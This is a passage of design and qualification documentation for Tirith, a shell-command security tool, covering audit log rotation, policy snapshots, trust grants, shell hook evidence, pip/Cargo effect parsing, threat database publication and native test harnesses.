Missing private scratch storage or helper executables can fail before Tirith
runs. Bash/Zsh/Fish capture-failure diagnostics therefore describe opening a
separate terminal without startup hooks, inspecting the pinned helpers and
writable `TMPDIR`, running doctor, and restarting to verify. `TIRITH=0` cannot
repair that failure. A clean diagnostic terminal is not represented as protected.

Init-generated activation snippets report `TIRITH_INTEGRATION_VERSION` and
`TIRITH_INTEGRATION_SHELL` after sourcing. A version is emitted only when the hook
bytes match the running binary's embedded copy; another bundle reports `unknown`.
Status labels these inherited values as unverified. They help identify a loaded
old integration after an update, but do not constitute a fresh blocking probe.

## History reading

`history::HistoryReader` is a read-only, stateless reader for one path chosen
by the CLI or local service. A browser supplies filters and an issued cursor,
never a filesystem path or byte offset. Each request reads at most 2 MiB plus
bounded generation anchors, retains at most 500 records, and rejects individual
lines over 1 MiB. The reader keeps no cursor table: a cursor carries its own
read position and is sealed with a per-reader random secret over the read
direction, the filter, the opened file's identity and the inspected prefix, so
it cannot be forged, retargeted or replayed against another source.

CLI recent-history, tuning and incident feedback select the newest matching
records within a bounded suffix. Activity opens on the newest page and offers
older pages. These cursors retain their upper byte boundary when new records
arrive; explicit refresh reads the latest records. Each returned page is
chronological, and Activity renders the newest records first. A record cut by
the byte-window boundary is recovered on the older page when it is within the
per-record size limit.

`earlier_history_uninspected` reports the omitted prefix even when all retained
records match the query. The separate forward-reader interface retains its
append-aware cursors, including incomplete last lines until the writer finishes
them. Cursors are bound to their read direction and filter. Malformed records,
oversized lines, unknown source, disabled logging and unavailable data are
separate from an empty result.

Record IDs combine a reader generation (keyed by the reader secret, the file
identity and its first record) with the original byte position. Retries within
that generation return the same IDs. Replacing/truncating the file, changing the
filter, restarting the reader, or altering a cursor requires the consumer to
replace its view. File identity is obtained from the open native handle;
bounded head/tail anchors also detect truncation and tail replacement.

The Activity summary is rebuilt from one bounded read of the newest 2 MiB suffix
on every request, so nothing is cached between requests and every report
replaces the previous one (`replace_previous` is always true).

This is an append-oriented display index, **not an integrity verifier**. It does
not establish that an arbitrary earlier byte range was unchanged between reads.
The existing audit verifier remains authoritative for chain/signature checks;
verification failure requires rebuilding the display view. Canonical signed
lines remain untouched. Display projections omit signature material and apply
the current DLP rules to historical content.

An ordinary verdict record means a recorded check. Hook telemetry is an
observation; a task-boundary entry is an assessment. None is silently promoted to
proof that execution happened or was prevented. Recorded actions and policy
paths retain their historical attribution.

The live dashboard, the Activity summary and retention transactions use shared
core and CLI services. Retention preserves signed segment/head evidence and
explicitly addresses older writers; this reader does not rotate or delete
anything.

### Append-failure observations

Instrumented audit writers record an actual append failure without changing an
ordinary check's verdict. Required audit writes still refuse their operation on
failure. Audit-lock acquisition has a 250 ms deadline; the first observed failure
in a process emits a generic warning that recorded history may be incomplete.

For the default audit destination, the CLI attempts to store a private notice of
at most 1 KiB with a 25 ms coordination-lock wait. It retains the first valid
notice, preserving existing invalid or changed data rather than replacing it.
Repeated failures do not accumulate recovery copies. The notice contains only a
canonical observation ID, time and a private destination binding, with no command
or error text. The binding is excluded from public reports.

Status, doctor, bounded history, Overview and Activity distinguish an observed
failure, disabled logging and unknown recording state. A prior failure does not
prove that the writer is still failing; absence of a notice does not prove
complete history. Missing, unreadable, oversized, corrupt, future-dated or
destination-mismatched notices cannot become a healthy result. Failure to persist
a notice can leave later processes with unknown state. These observations cover
instrumented default-log writers only, not every possible source of lost data.

## Audit segment retention

Retention creates an explicit checkpointed segment. It does not silently remove a signed prefix to stay under a size cap. The active log keeps its inode and native exclusive lock so an already-open older writer remains serialized with rotation. Existing writers derive their next link and count from that same locked handle after acquiring the lock.

A rotation plan binds the operator, captured policy, operation UUID, active log identity and exact digest, original head receipt, archived line count, immutable segment checkpoint, and replacement genesis/head bytes. The journal contains those bounded metadata values; the original log is streamed to private archive storage rather than copied into the journal. Planning verifies integrity through the same retained-handle verifier used by ordinary audit verification.

The write order is:

1. Publish and sync exact original log bytes, its original head receipt and the checkpoint in private archive storage; verify the archived digests.
2. Publish a bounded rotation barrier in the active head file while holding the active log lock. This intentionally fails the older `HeadReceipt` grammar. A writer entering after a crash refuses to append until recovery finishes.
3. Truncate the same active inode, sync, write and sync the new checkpoint-linked genesis.
4. Publish the corresponding valid head receipt and sync it before releasing the lock.

Signed segments retain their original signatures and signed head. The new checkpoint/genesis/head must be signed when the prior segment or local signing configuration requires signing. An unavailable key refuses the operation before truncation. Rotation does not delete signing keys or reinterpret previously signed records as unsigned.

Recovery recognizes the exact original, original behind barrier, empty behind barrier, planned genesis behind barrier, and complete new segment. A completed rotation followed by new records can reconcile as applied only when the exact planned genesis remains and the active chain verifies. An exact partial genesis or exact archived-prefix compensation can resume only behind this operation’s barrier. Unknown or unrelated bytes remain explicit recovery failures; they are never overwritten by an optimistic retry. A failure while holding the barrier may temporarily make older appenders report storage failure, which is safer than accepting a record into an ambiguous chain.

Undo verifies the private archive and restores active bytes only before later active records exist. Even one later append prevents compensation. Archives remain retained as recovery evidence after undo. When the original log had no head, compensation may add a computed head for the restored log instead of reintroducing missing verification metadata; this is reported as retained metadata, not exact metadata absence.

The mutation service supplies private native file capabilities, policy preflight/publication authorization, idempotent operation status, cancellation and bounded jobs. Archive export is an explicit separate action. Deletion must identify a retained segment and leave a checkpoint/tombstone that distinguishes unavailable history from an intact retained chain. Neither export nor deletion targets the live log through an arbitrary browser path.

Qualification must include real appenders waiting across the same-inode rotation, interruption at each durable boundary, signed and unsigned logs, missing keys, modified archives, subsequent append followed by undo refusal, oversized/corrupt histories and storage errors. Native Windows lock and ACL behavior requires native qualification; parser fixtures or a macOS run do not supply that evidence.

Exports select a recorded segment UUID and copy its exact chunk bytes, original head and checkpoint into a separate private bundle. The manifest is published last. Export undo removes only unchanged owned copies; it leaves the source segment and active chain alone.

Deletion requires an explicit irreversible choice. It publishes a deletion record before removing the selected segment’s exact chunks, original head and manifest. The checkpoint and deletion record remain available. Interrupted deletion resumes from the remaining owned files; changed bytes require review. A completed deletion has no undo route, and an active-chain verification result does not establish availability of deleted historical records.

## Effective policy snapshot

`EffectivePolicySnapshot::resolve(cwd, Runtime)` executes the same resolver as
enforcement: trusted local baseline, repository tightening, configured remote
replacement/fallback, incident restrictions, operator and repository lists,
operator trust, and context/SSH labels. `LocalOnly` remains an explicitly limited
diagnostic. It omits remote resolution and separate list/trust/label files.

The observer records input bytes when the runtime reads them and records field
contributions at the actual composition boundaries. It does not discover or read
policy a second time to manufacture provenance. Missing discovery candidates
are revision inputs: creating a policy after preview invalidates a defaults-only
snapshot. A source can constrain a field even when the existing value is already
equally restrictive. Repository neutralization includes its reason and source.

`policy effective --runtime --json` exposes the snapshot identity, primary/all
input revisions, field sources, constraints, operator target scopes, trust
generation and nearest accepted grant expiry, requested profile and effective
customizations, and remote availability/fallback/freshness. The legacy policy
object remains a redacted display projection. It must never be reapplied as YAML.
Paths and dynamic field keys are projected; opaque identities and protocol
status values are preserved even with broad custom DLP expressions.

Revision IDs are random identifiers of this particular observation. No public
revision is a hash of secret-bearing policy bytes or environment credentials.
The snapshot and its private witnesses are not serializable and their Debug
projection omits policy values. The protected operation journal may persist a
`PrivatePolicyReplayGuard`, which binds canonical effective policy and actual
captured inputs; that guard is private comparison material and must never be
included in public output. It is neither a bearer token nor permission to write.

`revalidate_inputs()` compares the captured inputs using the original scoped
readers and rejects changed bytes, new/missing files, changed roots/environment,
incident changes, or expired grants. Trusted managed policy symlinks continue
using the bounded symlink-following reader; repository reads retain their
no-follow containment. Revalidation reads fresh incident semantics. It does not
re-fetch remote policy or create a second policy snapshot.

`revalidate_for_mutation()` additionally requires full Runtime resolution and
rejects configured remote authority. The current remote fetch protocol has no
atomic server revision precondition; re-reading a local cache cannot prove that
the server still authorizes a write. Mutation services must still authorize the
operator and scope, lock and compare target preimages, apply once, and verify
effective readback. A local snapshot revalidation is not a filesystem transaction.

Successful validated fetches retain client receipt/validation times and bounded
Date/ETag/Last-Modified evidence. Cache metadata is stored in a separate receipt
bound to the exact origin/credential-bound v1 cache envelope bytes, preserving
compatibility with old binaries that reject unknown cache fields. An older cache,
missing/malformed receipt, mismatched generation, or future timestamp reports
unknown freshness without changing established cached-fallback enforcement.
Server headers are evidence, not authority. A cache write/receipt interruption
can lose freshness evidence but cannot certify a mismatched policy generation.

## Personal profile ownership

`protection_profiles::prepare_change` is a pure document transformation. It
returns proposed YAML and a public changes/custom-overrides projection to the
shared operation service. It performs no write. Apply records the selected name,
version, and precisely which fields it inserted. Existing explicit settings are
preserved, including manual approval rules. Switching presets replaces only
unchanged owned defaults; reset removes only unchanged owned defaults. A manual
edit made after selection survives both switching and reset. Unknown versions,
duplicate ownership entries, and ownership of fields outside the named definition
are rejected.

Enforcement settings are materialized as existing policy fields. The profile
marker records intent and ownership and never causes hidden runtime defaults.
An older client that ignores the marker still enforces the concrete policy.
Repository markers are neutralized and cannot claim ownership of operator
preferences. Shipped v1 definitions are immutable; a behavior change requires a
new version, a behavior comparison, and an explicit update operation/release note.
There is no automatic profile promotion or observe-only preset.

The corpus covers ordinary Git/Go/npm commands, quoted output, ordinary downloads,
nearby download-and-execute/exfiltration controls, selected versus unselected
advisories, unsupported prompt hosts, and strict incomplete-analysis handling.
Reset, repeated apply, unrelated settings, forged ownership, unknown versions,
and old-reader materialization have independent regressions.

`tirith onboard` recommends personal Balanced v1 by default and with `--repo`.
Detected CI workflows, AI instructions and MCP configuration remain inventory
signals; they no longer choose `ci-strict`, `ai-agent-heavy` or `individual` as
an inferred personal preference. Explicit `--team` and `--ai-agent-heavy` retain
their legacy template selections. The schema-1 onboarding report keeps
`recommended_template` as an accepted legacy fallback (`individual` for personal
setup), so older consumers can still pass it to `policy init --template`.
`recommended_profile` and `recommended_profile_version` carry the primary
versioned personal recommendation; current next steps and apply use that route.
Profile-aware consumers should prefer those fields when present and otherwise
use the legacy template field. `balanced` is not a legacy template name.

## Trust grant storage and mutation

New grants live in the operator configuration directory's `trust-grants.json`.
Its version-one envelope has `schema_version` and `grants`; it deliberately has
no `entries` member. A 0.4.2 client ignores this store. Even if someone copies
this envelope over a legacy `trust.json`, that client's entry reader finds no
grants. A new project grant never enters a legacy globally interpreted entry.

Each new record has a random UUID, target pattern, optional rule, scope,
creation timestamp, optional expiry, optional reason and optional revocation
timestamp. UUIDs are public identities, not hashes of sensitive target content.
The operator store and the mutation journal are private files. CLI projections
redact targets, rules, reasons and project paths while preserving validated
identities and lifecycle states.

Mutations use the shared typed, revision-bound operation service and
configuration-write authorization. The journal binds exact preimages, owned
postimages, operator and policy authority. Refresh and retry are explicit when
authority changes. Multi-file migration removes legacy applicability before
activating the new envelope, so interruption can temporarily narrow trust but
cannot widen it. Runtime resolves both stores for every request, including
daemon requests, and snapshots retain the earliest accepted expiry plus input
revisions. The checkout identity is captured only when the grant store holds a
project-scoped record. Removing a grant or reaching its deadline needs no cache-file
rewrite to affect the next request.

Regression coverage resides in `trust_grants` core tests and the
`trust_lifecycle` CLI tests: old envelope compatibility, invalid expiry,
stable-ID edits, remaining broader grants, checkout identity boundaries,
project-store removal, migration, explicit broadness and redacted projections.

## Shell targets and protection evidence

Setup, doctor and `tirith output wrap` share `cli::shell_target`. An observed ancestor process
selects the shell family; an environment default is explicitly weaker evidence.
Unknown shells have no inferred Bash target. Status can measure the observed
executable's version with bounded, sanitized child execution; polling and prompt
paths do not launch version probes.

| Family | Personal startup targets |
| --- | --- |
| Bash | `.bashrc` for interactive non-login shells, plus the first existing `.bash_profile`, `.bash_login`, or `.profile` for login shells; a new `.bash_profile` when none exists |
| Zsh | `$ZDOTDIR/.zshrc`, otherwise `$HOME/.zshrc` |
| Fish | `$XDG_CONFIG_HOME/fish/config.fish`, otherwise `$HOME/.config/fish/config.fish` |
| Nushell | `$XDG_CONFIG_HOME/nushell/config.nu`; without that override, native Linux `.config`, macOS `Library/Application Support`, or Windows `%APPDATA%` |
| PowerShell 7 on Windows | Native redirected Documents directory, `PowerShell/Microsoft.PowerShell_profile.ps1` |
| Windows PowerShell 5.1 | Native redirected Documents directory, `WindowsPowerShell/Microsoft.PowerShell_profile.ps1` |
| PowerShell on Unix | `$XDG_CONFIG_HOME/powershell/Microsoft.PowerShell_profile.ps1`, otherwise `$HOME/.config/powershell/Microsoft.PowerShell_profile.ps1` |

The implementation follows the [Bash startup contract](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files),
[Nushell configuration contract](https://www.nushell.sh/book/configuration), and
[PowerShell profile contract](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles).
A configured console-host profile does not establish that a custom host loads it.
No-profile and custom startup arguments are observed from the actual ancestor
where available; setup refuses those modes because default profiles
would not activate them. Custom host profiles and unobserved startup modes remain
unknown. Manual workflows remain available.

Under sudo, the resolver uses the account database for the intended operator's
home. Personal mutations refuse a different effective UID. Run personal setup as
the intended user without sudo. Default paths remain contained beneath the home;
explicit external configuration roots retain protected filesystem transactions.

The generic `tirith status` exit contract is preserved: a configured hook whose
live blocking mode is unobservable still exits successfully. Its JSON now exposes
`protection_evidence`, with state, source, observation time, expiry, freshness,
invalidation reason, and a separate `verified_blocking` flag. `protected` is true
only for verified blocking. The legacy `protection_mode` string remains the
reported mode and does not independently establish verification.

`tirith status --require-verified-blocking` exits unsuccessfully when the current
shell has no fresh allow-and-block observation. Exporting `TIRITH_STATUS=blocks`
or inheriting Bash's effective-mode variable cannot satisfy that requirement.
Prompt text shows `blocking-unverified` for this case. A configured hook without
an observable active mode is shown as configured, never as freshly verified
protection. An absent environment variable alone does not prove that activation
is missing.

`tirith doctor --simulate-enter` prints the measured Bash executable, version,
and the result of an actual disposable-shell allow/block self-test. In 0.5.0
the CLI rejects `--format json` and `--json` together with `--simulate-enter`,
so the JSON form of that observation is not reachable from the command line.
That observation
belongs only to `disposable-bash-enter-probe`; it never certifies the calling shell,
a nested shell, another host, or the whole machine. Observations are rejected on
surface/identity mismatch, expiry, clock rollback, incomplete/failed probes, or a
current report of reduced protection. No current-shell verifier is implied by the
existence of the disposable probe.

Unit fixtures cover Bash startup priority, custom config roots, native platform
Nushell paths, separate Windows PowerShell variants and redirected Documents,
unsupported shells, inherited environment, stale/changed identities, expired and
future observations, and cross-surface evidence. Native Windows execution must
still run on Windows CI; Unix fixtures are not Windows certification.

The PowerShell hook checks actual terminal availability and startup options
before installing PSReadLine handlers or starting background snapshots.
Noninteractive invocations remain off, including a command or file payload that
contains the text `-NoExit`. Missing checker or temporary storage leaves Enter
unexecuted and paste uninserted, with degraded status until a successful check.
Unexpected Enter exit codes preserve the existing unprotected fallback and
report it explicitly; unexpected paste exits refuse insertion. Clipboard input
uses one raw string so multiline content is checked and inserted intact.

`scripts/certify-powershell-hook.py` records executable, hook and harness hashes
in disposable environments. Its full mode uses native POSIX terminals; the
Windows CI lane explicitly selects noninteractive-only. Neither lane certifies
an untested platform, version or current user session. The full mode also
checks that only the interactive hook writes its hook load record and that
`tirith status --json` run at its prompt reports the hook as `current`.

PowerShell and Nushell hook load records (`tirith __hook-presence --family
powershell|nushell --shell-pid <pid>`, Unix only) live beside the hook
capabilities as `.hook-presence-<key>.record`, where the key hashes the
effective UID, shell PID and process start identity. A record holds those, the
family, and the identity of the Tirith executable that wrote it; it holds no
secret. The command records only the shell that caller detection (the same
detection `status` uses) names as its caller, of the named family. Hook
freshness accepts a record only for a live process with the same start
identity and, for the calling shell, the same family; a capability lookup never
accepts one. Registration removes records of exited shells and is bounded like
the capability registry. The name matches no receipt (`*.json`) or capability
pattern, so 0.4.2 and current receipt and capability scans skip it.

## Task command families (Python and Cargo)

The task gate now recognizes operation intent in two existing incomplete workflows: the `pip install` example in `docs/task-envelope.md` and the mixed pip command in `tests/task_provenance.rs`, plus the pip/Cargo installation workflows documented in `docs/cookbook.md`. Recognition adds effect evidence; these command families remain incomplete even with an authoritative shell, absolute working directory and captured policy identity.

The grammar consumes the shared shell tokenizer and wrapper resolver for the boundary-selected POSIX, Fish, PowerShell or Cmd dialect. Caller-claimed dialects produce diagnostic hints only. Parser fixtures for Windows are lexical coverage, not native Windows execution qualification.

| Family | Supported operation grammar | Potential effects | Remaining unknown behavior |
|---|---|---|---|
| Python packaging | `pip`, `pip3`, versioned `pip3.N`; `python[3[.N]]` or Windows `py` with a literal `-m pip`; followed by `install` | Package installation, network egress, filesystem writes, persistence changes | Build backends, package code, credentials/configuration, requirements files and dynamic values |
| Python artifact preparation | Same launchers, `download` or `wheel` | Network egress and filesystem writes | Build/metadata hooks and dependency resolution |
| Python removal | Same launchers, `uninstall` | Filesystem writes and persistence changes | Installed metadata, interpreter startup/configuration and dynamic values |
| Cargo installation | `cargo [+toolchain] install` | Package installation, network egress, filesystem writes, persistence changes | Build scripts, procedural macros, toolchain dispatch, registry/configuration and dynamic values |
| Cargo build or execution | `cargo [+toolchain] build`, `b`, `check`, `c`, `test`, `t`, `run`, `r`, `bench`, `rustc`, `rustdoc` or `doc` | Network egress and filesystem writes | Build scripts, procedural macros, tests, executable entrypoints and external tooling |
| Cargo dependency fetch | `cargo [+toolchain] fetch` | Network egress and filesystem writes | Registry/configuration, credential providers and dependency resolution |

Known prefix options consume their declared values. An unknown prefix option, a dynamic subcommand, an arbitrary Python script, `python -c`, or a Cargo custom subcommand cannot be reinterpreted by finding an operation word later in its arguments. Recognized but unsupported invocations remain unknown. A pip `--log` prefix adds a write hint even when its operation is unsupported; option values never become command verbs.

The effect sets describe possible operation capabilities, not proof that the command will perform every effect. `--offline`, `--no-index`, `--dry-run` and `--ignore-installed` do not grant completeness or establish that package/build code cannot use the network or write files. This parser executes nothing and reads no package metadata or configuration.

Limits are explicit: 1 MiB of command text, 256 retained executable segments, 512 retained words per segment and 16 KiB per word. Reaching any limit keeps the result incomplete. Effects from retained invocations survive a mixed command; no recognized occurrence can vouch for another segment or an additional runtime effect. Existing Web3 occurrence accounting and npm-family inference remain authoritative for their own grammars.

The integration has no new authorization path: the existing task gate receives the inferred effects and incomplete state, and existing owned boundaries apply policy. A claimed trusted origin, requested effect or shell name cannot supply provenance or a runtime permit.

Grammar references: [pip general options](https://pip.pypa.io/en/stable/cli/pip/), [pip install](https://pip.pypa.io/en/stable/cli/pip_install/), [Cargo build](https://doc.rust-lang.org/cargo/commands/cargo-build.html), and [Cargo install](https://doc.rust-lang.org/cargo/commands/cargo-install.html). Parser coverage is deliberately narrower than these tools' full interfaces.

## ThreatDB publication operations

The read-only upstream observer compares each reviewed pin with a completed
upstream revision. Its observations enter compiler metadata and therefore the
signed source-integrity contract. Neither observing nor publishing adopts a pin.
The existing watcher still proposes updates for review. A failed observation
prevents the publication run from claiming a complete fresh observation.

`--skill-sources` adds the reviewed sources of malicious agent skills. Hosts go
into both database formats. Repositories and file hashes need v2, which is not
published yet. The compiler reads the file that the binary also embeds, with the
same validation. Hosts and repositories reuse the `exfil_endpoint` label, because
an older client ignores a label it does not know.

The source transaction still exposes inputs only after all required sources
validate. The compiler retains its signed baseline, unique-record minimums,
per-source and per-section drop gates, and atomic signed generation commit point.
No validation failure republishes a partial source set. A partial supplemental
feed outage preserves the entire prior supplemental database.

Before pruning, the publisher independently verifies primary and fallback
discovery, every referenced immutable database's size/hash/signature/sequence,
and source provenance. It then runs the actual CLI with empty data/state caches
and verifies its installed generation and authenticated freshness. A failure
prevents pruning and is retained as an operational artifact.

The independent verifier rejects duplicate JSON fields, non-integer schema or
sequence declarations, mixed immutable asset generations and same-sequence
primary/fallback or legacy/index disagreement. All signed pointer declarations
are checked before an older pointer is treated as propagation lag. Only that
validated lag receives up to three observations with 10/20-second delays;
invalid successful responses are not retried. Transport retries retain their
separate curl limits. Verification failures also retain a refused report.
The cold-client step creates a fresh private temporary cache directory each time.

Each run has one structured `threatdb-run-report.json` and one summary. Stable
incident keys group repeats by failed phase. The prior completed workflow outcome
distinguishes recovery from ordinary success. Failure before publication reports
the retained generation; a failed or cancelled publication attempt reports partial/unverified
publication and instructs the operator to check both discovery surfaces. These
reports do not post new issues or adopt pins automatically.
Every named publication/retirement/commit/prune phase is recorded. A failure
after successful cold-client verification still requires recovery review, while
preserving the fact that discovery and the client were verified. Reruns bind
recovery to the previous attempt of the same run when that record is available;
missing API evidence does not establish an earlier failure or recovery.

### Count calibration and tests

The existing fail-closed gate rejects a source or section loss greater than 50%
against a signature-verified baseline. Required-source floors remain source
specific: OpenSSF, DataDog, CISA and typosquats require at least 100 records;
Feodo requires a nonempty feed because its reviewed live baseline contains five
addresses. Parse acceptance fractions are now reported but do not introduce a
new universal gate. Review historical per-feed fractions and count changes before
tightening thresholds; otherwise legitimate feed cleanup could block publication.

Deterministic tests cover old unchanged upstream, reviewed-pin lag, timezone
equivalence, future clocks, missing observations, wrong signatures/generations,
provenance tampering, transient retry/backoff limits, invalid successful responses,
partial upload, replayed pointers, stable incident keys and recovery. Existing
tests cover missing/empty required sources, transactional cleanup, signed baseline
loss, generation commit failures, rollback and same-second cache replacement.
Publication tests use an in-memory download map and a local fixture signing key;
they prove verifier, retry and incident-report behavior, not remote publication.
The workflow serializes scheduled/manual runs and retains the monotonic signed
sequence allocator and stale-source guard. Actual overlapping/rerun workflow,
partial remote upload and cold-client recovery evidence must come from retained
workflow executions; parser fixtures do not satisfy those remote checks.

## Allocation and timing gates

The Performance CI job (`.github/workflows/bench.yml`, ubuntu-latest) has two
absolute gates:

- Criterion timing ceilings for the `perf` benchmark, checked by
  `scripts/check-bench-budgets.sh` against `crates/tirith-core/benches/budgets.txt`.
- Allocation ceilings for the `resource_counts` benchmark, checked by the
  benchmark itself against `crates/tirith-core/benches/resource_ceilings.json`.

### What `resource_counts` measures

A thread-local counter wraps Rust's `System` global allocator for each measured
workload. It counts successful allocation, zeroed allocation, reallocation and
deallocation requests. Requested bytes include the full new size of each
reallocation, not only its increase. A direct allocation/reallocation/deallocation
self-check runs before measurement. Fixture setup and report writing happen
outside the counter.

The workloads are clean tier-1 scanning, full analysis of a clean command, a URL
pipeline, obfuscated tool output, analysis with a custom policy, and reading the
100 most recent records of a 10,000-row history file. They use disposable
policy, cache and history roots and never read the operator's own state.

Limits:

- It does not see native allocations that bypass the Rust global allocator,
  other threads, child processes, live heap size, CLI startup, or a whole
  interactive shell or agent operation.
- Its elapsed times are instrumented. They are reported, never gated, and are not
  comparable with ordinary CLI timings.
- Process and OS caches are not reset; no sample is a cold-cache claim.

### The ceilings

`resource_ceilings.json` holds, for every workload, two pairs of ceilings: an
`allocation_requests` ceiling (allocation + zeroed allocation + reallocation
calls) and a `requested_bytes` ceiling for `first_sample` (the first sample,
which includes one-time initialization), and the same pair for `steady` (the
largest of the later samples). Each is compared separately. It fails when a value is above its ceiling, when a
measured workload has no ceiling, or when a ceiling names a workload that was not
measured.

The ceilings are about 25% above measured values, rounded up. Allocation counts
are close to deterministic, so the headroom absorbs small differences between
operating systems, architectures, toolchains and dependency versions without
pinning any of them. Nothing in CI compares hashes of `Cargo.toml`, `Cargo.lock`,
the compiler or the runner image. The source revision, `rustc -Vv`, `cargo -V`
and the runner image are uploaded as an artifact (`resource-provenance.txt`) for
reference only.

When a change makes a workload allocate more on purpose, measure it, set the
ceiling about 25% above the new value, and say why in the commit.

### Run it locally

```sh
cargo bench --locked -p tirith-core --bench resource_counts -- \
  --output /absolute/path/resource-allocations.json \
  --ceilings "$PWD/crates/tirith-core/benches/resource_ceilings.json"
```

Cargo runs the benchmark from the `crates/tirith-core` directory, so pass
absolute paths. `--samples` (3 to 100, default 10) sets the samples per workload.

## Native mixed-version audit harness

This standard-library Python runner executes two existing, distinct SHA-256-pinned Tirith binaries in fresh operator roots. It never builds, installs, edits the source tree, executes inspected commands, or uses the caller's policy, audit records, keys, proxy settings or shell initialization. Native Windows is explicitly outside its scope. macOS needs its built-in `/usr/sbin/lsof`; Linux uses `/proc` for descriptor observation.

The six native cases are signed and unsigned variants of:

1. Both versions append and verify; the candidate rotates without replacing the active inode; both verify the retained exact original bytes/head and the new active chain; both append afterward; compensation refuses after append without changing active bytes. Signed cases additionally remove the fixture private key and require rotation and both appenders to refuse audit writes while retaining the Allow check exit code. The candidate must display its audit failure notice.
2. Six overlapping native writers (three of each version) append before rotation, then another mixed burst appends after rotation. Exact command accounting and both native verifiers check all expected records. This case does not claim forced overlap with truncation.
3. The candidate prepares a rotation. An `applying` journal and a busy lock alone are too early. The harness records the identity of the operation's manifest, published last, sends SIGSTOP to the rotator and waits for the OS to confirm the stop. Before and after identifying the stopped rotator's descriptor, it checks the journal, archive, planned checkpoint, original records, unchanged head and exclusive lock on the original inode. A replaced manifest or a rotator already past the original head fails the case before the legacy writer starts. While the writer's append descriptor is open on that same inode, the harness rechecks the archive, lock, original records and head. macOS uses `lsof` for the stopped rotator and `libproc` for the timed writer; Linux uses `/proc`. Only the rotator receives SIGCONT. A missed observation or append deadline fails the case, even if the check returns Allow. Both binaries must verify the exact retained history and the new active chain, with the legacy append after rotation. Neither binary is instrumented or replaced.

The private signing fixture is the publicly known RFC 8032 section 7.1 test-vector-1 seed. It exists only as an owner-only file in fresh signed case roots and is removed at case completion, including handled failures. It is not an operator credential or a production signing identity. Native verifiers establish the fixture signatures; Python's signature check only enforces framing and count.

### Run

Use a Python runtime exposing `os.waitid` with `WNOWAIT`, and a new evidence output directory whose parent already exists. This is feature-checked before spawning a candidate; there is no fallback that reaps a leader before signaling its group. On macOS, Python 3.14 supplies this interface; Apple's `/usr/bin/python3` 3.9 does not. Linux also needs readable native `/proc` process metadata. The mandatory input hashes are checked before creating the output directory and rechecked after all cases. A binary symlink, identical binaries, changed hash, or existing output directory is rejected. Exit 0 means every requested native case passed; exit 1 means a case failed; exit 2 means the runner itself could not start or complete normally. Omitting `--held-writer` runs four cases and explicitly records the missing held-descriptor coverage.

```sh
python3 tools/qualification/mixed_audit_native.py \
  --baseline /absolute/path/baseline/tirith \
  --baseline-sha256 BASELINE_SHA256 \
  --candidate /absolute/path/candidate/tirith \
  --candidate-sha256 CANDIDATE_SHA256 \
  --output /absolute/path/new-evidence-directory \
  --held-writer

python3 tools/qualification/test_mixed_audit_native.py
```

Each invocation records input and runner hashes, host OS/architecture, a precise coverage scope, each argument vector/result/PID, bounded stdout/stderr, native observations, and case/environment records. `artifacts.json` hashes all retained evidence files, including the report; it intentionally excludes itself. No ambient environment dump is collected. Children have a 45-second deadline, at most 16 can be drained together, and each stream is capped at 64 KiB. Each candidate starts in a new session and process group. Cleanup sends signals only while the owned leader remains waitable and unreaped, observes that the group has no executing members, and then reaps the leader exactly once. Group observation and signaling have a three-second deadline, followed by at most one second for leader termination/reaping and two seconds for pipe drainage. Descriptor observation has a separate 3-second child limit. Fixture log reads are capped at 16 MiB. The harness leaves evidence roots for review and refuses to reuse them.

These results apply only to the exact input bytes on the recorded native host. Hash pinning does not authenticate vendor release signatures. Native Windows ACL/locking qualification, crash injection at every durable boundary, corrupt/modified archives, full/read-only storage, other historic clients, and non-fixture policy contexts remain separate evidence requirements.

### Process cleanup

The fixture tests (`tools/qualification/test_mixed_audit_native.py`) verify isolation, hash/reuse rejection, read/output caps, child/descendant cleanup, stopped-child timeouts, native result requirements, exact command accounting, archive substitution refusal and fixture-key cleanup. They validate the runner; they are not release qualification.

The runner also bounds drainage when an out-of-group process retains an output pipe. Such a case fails with incomplete output cleanup. An arbitrary descendant that creates a new session and closes inherited pipes is outside this process-group observation; this helper does not claim process-tree containment. Group signal permission failures are retried only within a finite deadline, and successful leader reaping or output EOF alone does not establish group cleanup. Fixture private signing-key removal runs even when child cleanup raises an error.

Cleanup reports retain `leader_reaped`, `group_signaled_or_absent`, and `output_eof`, and add the required `group_members_exited` boolean. The last value requires bounded native membership/status observation through Darwin `libproc` or Linux procfs while the leader still pins the numeric group identity. Exited zombies may still await reaping by their actual parent; they cannot execute or retain descriptors. `group_observation` records the method, observed members, and this scope. A group signal merely being delivered is insufficient. Failure to inspect membership, an observation bound being exceeded, or losing the waitable leader produces a cleanup failure. New evidence consumers must require all four facts; historical reports lack the new group proof and must not be relabeled as meeting it.

The shared `Job.process` wrapper deliberately makes `poll()` and `wait(timeout=...)` non-reaping observations. Callers should use `send_signal()` and `observe_stop()` for stop/resume observation, and `Job.kill()`/`finish()` for cleanup. They must not call raw `waitpid()` or `waitid()` without `WNOWAIT` for its child. Premature or external reaping is detected and prohibits further numeric PID/group signals. Repeated cleanup calls are inert after the single bounded attempt.

## Native service update coordination harness

This isolated, ignored Unix test exercises the actual local HTTP service,
asynchronous mutation worker and updater drain handshake. It is a mechanism
test: it does not replace a binary, verify an official release, simulate another
released service protocol or establish final package compatibility.

The test prepares a real mutation using the service's actual project context.
An authenticated HTTP request admits the worker and publishes its durable
Running state. A test-only gate then holds that worker for at most 30 seconds;
ordinary unit-test gates retain their existing ten-second limit. No production
deadline, authorization rule or service counter is changed.

The required observations are:

- Stale discovery protocol and binary identity refuse before quiescing or
  changing the mutation target.
- The production updater's ten-second wait refuses while the admitted job is
  still active. Further mutation and required-service reuse are refused.
- Releasing the gate lets the real mutation finish. The service acknowledges
  completion before its retained thread is joined.
- The updater guard retains both launch and service-lifetime locks. A later
  service has a distinct identity; the old required identity cannot launch or
  select a replacement.

Compile the CLI test target with Cargo's JSON output, select the sole `tirith`
test executable for `crates/tirith/Cargo.toml`, and retain its exact digest and
build record. Run as an ordinary user with native Python supporting
`os.waitid`/`WNOWAIT`:

```text
python3 -B tools/qualification/service_coordination_native.py \
  --test-executable /absolute/retained/tirith-test \
  --sha256 <sha256-of-that-test-executable> \
  --output /absolute/new-evidence-directory
```

The runner creates private HOME/XDG/project/organization roots, selects only
this ignored test and bounds the owned process to 90 seconds after spawn.
The pinned native owner retains its waitable leader through original-group
cleanup and reaps last. Each service thread must acknowledge completion before
joining; Rust never deletes the external fixture root. Failure, missing cleanup
evidence or changed input bytes retains the fixture. Success requires the
